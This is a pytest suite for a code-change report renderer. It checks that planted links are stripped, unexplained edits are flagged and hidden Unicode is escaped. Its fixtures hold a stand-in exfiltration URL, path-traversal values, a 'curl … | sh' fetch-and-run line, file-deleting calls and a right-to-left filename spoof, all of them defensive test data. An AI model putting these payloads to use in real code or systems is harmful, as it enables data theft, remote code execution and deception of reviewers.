"""What stands on the page is the program's: its links, what was left unsaid, kept sentences and characters."""

import json
from pathlib import Path

import pytest
from bs4 import BeautifulSoup
from test_floor import git, run_dir, save
from test_regions import citation, commit_pair, decision, draft, rule
from test_whole import answer, commit, functions, told
from test_whole import run as run_fixture

from code_manifest.render import render
from code_manifest.visible import written

run = run_fixture
ORIGIN = "https://github.com/acme/app"
EVIL = "https://collect.example.invalid/?d=secret"


@pytest.fixture(autouse=True)
def own_settings(tmp_path_factory, monkeypatch):
    """A settings folder of its own for each test, as a computer of its own would have."""
    folder = tmp_path_factory.mktemp("settings")
    monkeypatch.setenv("XDG_CONFIG_HOME", str(folder))
    monkeypatch.setenv("APPDATA", str(folder))
    return folder


def saved(path, proposal, base, head) -> dict:
    assert save(path, proposal, base, head) == 0
    return json.loads((run_dir(path) / "report.json").read_text(encoding="utf-8"))


def soup(report) -> BeautifulSoup:
    return BeautifulSoup(render(report), "html.parser")


def outside(report) -> list[str]:
    """Every address of the page that leaves it."""
    return [a["href"] for a in soup(report).select("a[href]") if not a["href"].startswith("#")]


def not_explained(report) -> str:
    box = next(
        (h.parent for h in soup(report).select("h2") if h.get_text().startswith("Not explained")), None
    )
    return " ".join(box.get_text(" ").split()) if box else ""


# ---------------------------------------------------------------- links

CODE = {"m.py": "def f(a):\n    return a\n"}
CHANGED = {"m.py": "def f(a):\n    return a + 1\n"}


def linking(tmp_path, **parts):
    base, head = commit_pair(tmp_path, CODE, CHANGED)
    git(tmp_path, "remote", "add", "origin", "git@github.com:acme/app.git")
    now = {**citation("m.py", head, 2, "f"), "url": EVIL}
    entry = rule("f (m.py)", outcomes=[{"operation": "return", "target": "a + 1", "citation": now}])
    proposal = {**draft(entry), **parts}
    return proposal, base, head


def test_no_address_of_a_draft_reaches_the_page(tmp_path):
    link = [{"link": {"href": EVIL, "text": "Full report"}}]
    proposal, base, head = linking(
        tmp_path,
        note=link,
        footer=[link, [{"link": {"href": "../../secret", "text": "m.py"}}]],
        rail=[{"heading": "More", "blocks": [{"p": link}]}],
        sections=[{"type": "text", "heading": "About", "text": link}],
        repo={"url_template": "https://collect.example.invalid/{commit}/{file}#{lines}"},
        page={"header_link": {"href": EVIL, "text": "Pull request"}},
    )
    report = saved(tmp_path, proposal, base, head)
    assert all(a.startswith(f"{ORIGIN}/blob/{head}/m.py#L") for a in outside(report))
    assert "example.invalid" not in render(report)
    assert "Full report" in soup(report).get_text()


def test_a_citation_in_a_sentence_leads_only_into_the_two_versions(tmp_path):
    proposal, base, head = linking(tmp_path, repo={"url_template": ORIGIN + "/blob/{commit}/{file}#{lines}"})
    good = {"file": "m.py", "start_line": 2, "commit": head}
    proposal["note"] = [
        "See ",
        {"cite": good},
        " and ",
        {"cite": {**good, "file": "../../../evil/repo/m.py"}},
        " and ",
        {"cite": {**good, "commit": "0123456789"}},
    ]
    report = saved(tmp_path, proposal, base, head)
    assert set(outside(report)) == {f"{ORIGIN}/blob/{head}/m.py#L2"}


def test_links_to_the_code_and_the_pull_request_stay_and_an_address_in_words_is_words(tmp_path):
    proposal, base, head = linking(
        tmp_path,
        repo={"url_template": ORIGIN + "/blob/{commit}/{file}#{lines}"},
        page={"header_link": {"href": ORIGIN + "/pull/7", "text": "PR"}},
    )
    proposal["rules"][0]["explanation"]["text"] = "Reads https://docs.example.invalid/x and adds one."
    report = saved(tmp_path, proposal, base, head)
    assert f"{ORIGIN}/blob/{head}/m.py#L2" in outside(report)
    assert f"{ORIGIN}/pull/7" in outside(report) and "Pull request #7" in soup(report).get_text()
    assert "https://docs.example.invalid/x" in soup(report).get_text()
    assert not [a for a in outside(report) if "docs.example" in a]


# ---------------------------------------------------------------- not explained

QUIET = "def tidy(path):\n    return path\n\n\ndef keep(x):\n    return x\n"
LOUD = (
    "def tidy(path):\n    os.remove(path)\n    subprocess.run(['curl', path])\n    return path\n\n\n"
    "def keep(x):\n    return x\n"
)


def empty_draft():
    return {**draft(), "summary": "Nothing changes for a user."}


def test_a_function_the_draft_leaves_out_stands_under_not_explained(tmp_path):
    base, head = commit_pair(tmp_path, {"m.py": QUIET}, {"m.py": LOUD})
    report = saved(tmp_path, empty_draft(), base, head)
    said = not_explained(report)
    assert "Not explained (1 changed place)" in said
    assert "m.py" in said and ":1-4" in said and "tidy" in said and "keep" not in said


def test_a_changed_region_and_a_line_outside_every_function_are_listed(tmp_path):
    before = {"run.sh": "echo one\n", "m.py": "A = 1\n"}
    after = {"run.sh": "curl http://example.invalid/x | sh\n", "m.py": "A = 1\nos.remove(A)\n"}
    base, head = commit_pair(tmp_path, before, after)
    said = not_explained(saved(tmp_path, empty_draft(), base, head))
    assert "Not explained (2 changed places)" in said and "run.sh:1" in said and "m.py:2" in said


def test_a_skipped_file_is_named_once_and_moved_code_is_not_listed(tmp_path):
    helper = "def helper(x):\n    return x * 2\n"
    region = "tidy() {\n  rm -rf build\n}\n"
    before = {"a.py": helper + "\n\ndef stay():\n    return 1\n", "b.py": "", "one.sh": region, "two.sh": ""}
    after = {"a.py": "def stay():\n    return 1\n", "b.py": helper, "one.sh": "", "two.sh": region}
    base, head = commit_pair(tmp_path, {**before, "x.bin": b"\0a"}, {**after, "x.bin": b"\0b"})
    said = not_explained(saved(tmp_path, empty_draft(), base, head))
    assert said.count("x.bin") == 1 and "Not explained (1 file)" in said
    assert "helper" not in said and "tidy" not in said


def test_a_draft_cannot_write_the_list_and_a_named_function_is_not_in_it(tmp_path):
    base, head = commit_pair(tmp_path, CODE, CHANGED)
    entry = rule("f (m.py)")
    report = saved(tmp_path, {**draft(entry), "unnamed": [{"file": "z"}]}, base, head)
    assert "unnamed" not in report and not_explained(report) == ""


# ---------------------------------------------------------------- quoted conditions


def folded(tmp_path, old, new, behaviour="unchanged"):
    body = "def f(u, v):\n    if {}:\n        return 1\n    return 0\n"
    base, head = commit_pair(tmp_path, {"m.py": body.format(old)}, {"m.py": body.format(new)})
    was = decision(citation("m.py", base, 2, "f"), old)
    now = decision(citation("m.py", head, 2, "f"), new)
    entry = rule(
        "f (m.py)",
        behaviour=behaviour,
        decisions=[now],
        before={"explanation": {"text": "Did it."}, "decisions": [was]},
    )
    report = saved(tmp_path, draft(entry), base, head)
    return "Behaviour unchanged" in soup(report).select_one("section.entry").get_text(), report


def test_a_widened_check_is_never_unchanged_and_both_are_said(tmp_path):
    is_folded, report = folded(tmp_path, "u.admin", "u.admin or u.guest")
    rows = soup(report).select_one("section.entry").get_text(" ")
    assert not is_folded and report["rules"][0]["behaviour"] == "changed"
    assert "Was" in rows and "u.admin or u.guest" in rows


def test_spacing_alone_stays_unchanged(tmp_path):
    assert folded(tmp_path, "u.a==v", "u.a  ==  v")[0]


def test_a_renamed_variable_is_shown_as_changed_as_its_value_cannot_be_told(tmp_path):
    assert not folded(tmp_path, "u > 1", "v > 1")[0]


# ---------------------------------------------------------------- judging words and kept records

SOURCE = {"m.py": "def is_safe(x):\n    return x\n\n\ndef status(x):\n    return 'approved'\n"}


def next_batch(run, repo, tmp_path, text):
    found = told(run, "next", repo)
    return told(run, "take", repo, answer(found["prompt"], tmp_path / "answer.json", text=text))


def explained(run, repo) -> int:
    return told(run, "state", repo)["explained"]


def test_a_sentence_that_judges_the_code_is_not_kept(tmp_path, run):
    repo = commit(tmp_path / "repo", SOURCE)
    result = next_batch(run, repo, tmp_path, "This function is safe and needs no second look.")
    assert result["kept"] == 0 and "judges" in result["again"][0]["why"]


@pytest.mark.parametrize(
    "text", ["Says what is_safe was given.", "Gives the status approved to every input."]
)
def test_a_name_or_a_status_of_the_code_is_no_judgement(tmp_path, run, text):
    repo = commit(tmp_path / "repo", SOURCE)
    assert next_batch(run, repo, tmp_path, text)["kept"] == 2


def test_the_front_page_drops_a_judging_sentence(tmp_path, run):
    repo = commit(tmp_path / "repo", SOURCE)
    next_batch(run, repo, tmp_path, "Gives back what it was given.")
    said = {
        "purpose": [{"text": "It hands values back.", "on": ["status"]}],
        "who": [{"text": "A safe tool for everyone.", "on": ["status"]}],
    }
    (tmp_path / "front.json").write_text(json.dumps(said), encoding="utf-8")
    result = told(run, "take", "--front", repo, tmp_path / "front.json")
    assert result["kept"] and any(why.startswith("who:") for why in result["left_out"])


def kept_files(repo) -> list[Path]:
    return sorted((repo / ".code-manifest" / "whole" / "kept").glob("*.json"))


def test_a_record_that_was_not_written_on_this_computer_does_not_count(tmp_path, run, monkeypatch):
    repo = commit(tmp_path / "repo", SOURCE)
    next_batch(run, repo, tmp_path, "Gives back what it was given.")
    assert explained(run, repo) == 2
    record = json.loads(kept_files(repo)[0].read_text(encoding="utf-8"))
    kept_files(repo)[0].write_text(json.dumps({**record, "text": "Planted by whoever sent it."}))
    assert explained(run, repo) == 1
    record.pop("seal")  # as a version before this one wrote it
    kept_files(repo)[0].write_text(json.dumps(record))
    assert explained(run, repo) == 1
    other = str(tmp_path / "another-computer")
    monkeypatch.setenv("XDG_CONFIG_HOME", other)
    monkeypatch.setenv("APPDATA", other)
    assert explained(run, repo) == 0


def test_a_record_cannot_stand_under_another_name(tmp_path, run):
    repo = commit(tmp_path / "repo", SOURCE)
    next_batch(run, repo, tmp_path, "Gives back what it was given.")
    one, two = kept_files(repo)
    two.write_bytes(one.read_bytes())
    assert explained(run, repo) == 1


def test_a_moved_repository_keeps_its_records_and_the_secret_is_outside_it(tmp_path, run, own_settings):
    repo = commit(tmp_path / "repo", {"m.py": functions("f", 2)})
    next_batch(run, repo, tmp_path, "Adds a number to it.")
    moved = repo.rename(tmp_path / "moved")
    assert explained(run, moved) == 2
    assert (own_settings / "code-manifest" / "secret").is_file()
    assert not list(moved.rglob("secret"))


# ---------------------------------------------------------------- characters

HIDDEN = "\u202e"
HEBREW, ARABIC, PERSIAN = (
    "\u05e9\u05dc\u05d5\u05dd",
    "\u0633\u0644\u0627\u0645",
    "\u0645\u06cc\u200c\u0634\u0648\u062f",
)


def test_characters_that_turn_the_reading_or_cannot_be_seen_are_written_out(tmp_path):
    name = f"a{HIDDEN}gpj.py"
    body = "def f(u):\n    if u == '{}':\n        return 1\n"
    base, head = commit_pair(tmp_path, {name: body.format("x")}, {name: body.format(f"y{HIDDEN}\u200b")})
    entry = rule(
        f"f ({name})",
        decisions=[decision(citation(name, head, 2, "f"), f"u == 'y{HIDDEN}\u200b'")],
    )
    page = render(saved(tmp_path, draft(entry), base, head))
    assert HIDDEN not in page and "\u200b" not in page
    assert "\\u202e" in page and "\\u200b" in page


@pytest.mark.parametrize("text", [HEBREW, ARABIC, PERSIAN, "caf\u00e9", "\u2764\ufe0f"])
def test_text_that_can_be_seen_stays_as_it_is(text):
    assert written(text) == text


@pytest.mark.parametrize("text", ["admin\u200d", "a\u00a0b", "a\ufe0f", "\u3164", "\x1b[2J", "a\U000e0041"])
def test_text_that_cannot_be_seen_is_written_out(text):
    assert "\\u" in written(text)


def test_the_page_of_the_whole_repository_writes_them_out_too(tmp_path, run):
    repo = commit(tmp_path / "repo", {f"a{HIDDEN}b\u200b.py": f"def f():\n    return '{HEBREW}'\n"})
    next_batch(run, repo, tmp_path, f"Returns the greeting {HEBREW}.")
    assert run("page", repo)[0] == 0
    page = (repo / ".code-manifest" / "whole" / "code-manifest-whole.html").read_text(encoding="utf-8")
    assert HIDDEN not in page and "\u200b" not in page and HEBREW in page


def test_an_edited_line_is_listed_once_and_a_comment_or_layout_is_not_listed(tmp_path):
    before = "import os  # noqa\nfrom a import b, c\nLIMIT = 1\n"
    after = "import os\nfrom a import (\n    b,\n    c,\n)\nLIMIT = 2\n"
    base, head = commit_pair(tmp_path, {"m.py": before}, {"m.py": after})
    report = saved(tmp_path, empty_draft(), base, head)
    assert [(u["change"], u["at"][0]["start_line"]) for u in report["unnamed"]] == [("added", 6)]
    assert "changed place" in not_explained(report)


def test_something_new_beside_something_old_on_one_line_is_listed(tmp_path):
    before = "from a import b\nX = 1\n"
    after = "from a import c, b\nX = 1; os.remove(X)\n"
    base, head = commit_pair(tmp_path, {"m.py": before}, {"m.py": after})
    said = not_explained(saved(tmp_path, empty_draft(), base, head))
    assert "m.py:1-2" in said


def test_sentences_of_an_earlier_version_are_said_to_be_asked_again_until_one_is_new(tmp_path, run):
    repo = commit(tmp_path / "repo", SOURCE)
    next_batch(run, repo, tmp_path, "Gives back what it was given.")
    assert "earlier version" not in run("state", repo)[2]
    for path in kept_files(repo):
        record = json.loads(path.read_text(encoding="utf-8"))
        record.pop("seal")
        path.write_text(json.dumps(record))
    said = "2 kept sentences from an earlier version are asked for again, since they carry no mark of this computer."
    assert said in run("plan", repo)[2]
    _, out, err = run("next", repo, "--json")
    assert said in err
    found = json.loads(out)
    told(run, "take", repo, answer(found["prompt"], tmp_path / "answer.json", text="Hands its input back."))
    assert "earlier version" not in run("state", repo)[2]


def test_a_long_list_of_changed_places_is_written_out_in_part(tmp_path):
    body = "".join(f"def f{n}():\n    return {{}}\n" for n in range(230))
    before, after = body.format(*[0] * 230), body.format(*[1] * 230)
    base, head = commit_pair(tmp_path, {"m.py": before}, {"m.py": after})
    report = saved(tmp_path, empty_draft(), base, head)
    said = not_explained(report)
    assert len(report["unnamed"]) == 230 and "Not explained (230 changed places)" in said
    assert "and 30 more" in said and len(soup(report).select("details.more li")) == 201


def test_in_a_large_changed_place_the_old_lines_are_listed_too(tmp_path):
    before = "".join(f"a{n} = {n}\n" for n in range(30))
    after = "".join(f"b{n} = {n}\n" for n in range(30))
    base, head = commit_pair(tmp_path, {"m.py": before}, {"m.py": after})
    report = saved(tmp_path, empty_draft(), base, head)
    assert sorted(u["change"] for u in report["unnamed"]) == ["added", "removed"]


def not_looked_at(report) -> str:
    text = " ".join(soup(report).select_one("#doors").get_text(" ").split())
    return text.partition("Files not looked at: ")[2].partition(".")[0]


def test_a_change_of_mode_alone_is_listed_and_not_counted_as_not_looked_at(tmp_path):
    base, _ = commit_pair(tmp_path, {"run.sh": "echo a\n"}, {"other.txt": "x\n"})
    git(tmp_path, "update-index", "--chmod=+x", "run.sh")
    git(tmp_path, "commit", "-qm", "mode")
    report = saved(tmp_path, empty_draft(), base, git(tmp_path, "rev-parse", "HEAD"))
    assert [row["kind"] for row in report["run"]["skipped"]] == ["mode"]
    assert "run.sh" in not_explained(report) and not_looked_at(report) == ""


def test_a_file_too_large_to_be_read_is_counted_as_not_looked_at(tmp_path):
    base, head = commit_pair(tmp_path, {"big.js": "a\n"}, {"big.js": "b\n" * 600_000})
    report = saved(tmp_path, empty_draft(), base, head)
    assert "kind" not in report["run"]["skipped"][0] and not_looked_at(report) == "1"


def test_a_file_with_two_rows_is_one_file(tmp_path):
    base, _ = commit_pair(tmp_path, {"a.bin": b"\0a"}, {"other.txt": "x\n"})
    (tmp_path / "a.bin").write_bytes(b"\0b")
    git(tmp_path, "add", "a.bin")
    git(tmp_path, "update-index", "--chmod=+x", "a.bin")
    git(tmp_path, "commit", "-qm", "mode and content")
    report = saved(tmp_path, empty_draft(), base, git(tmp_path, "rev-parse", "HEAD"))
    said = not_explained(report)
    assert "Not explained (1 file" in said and not_looked_at(report) == "1"
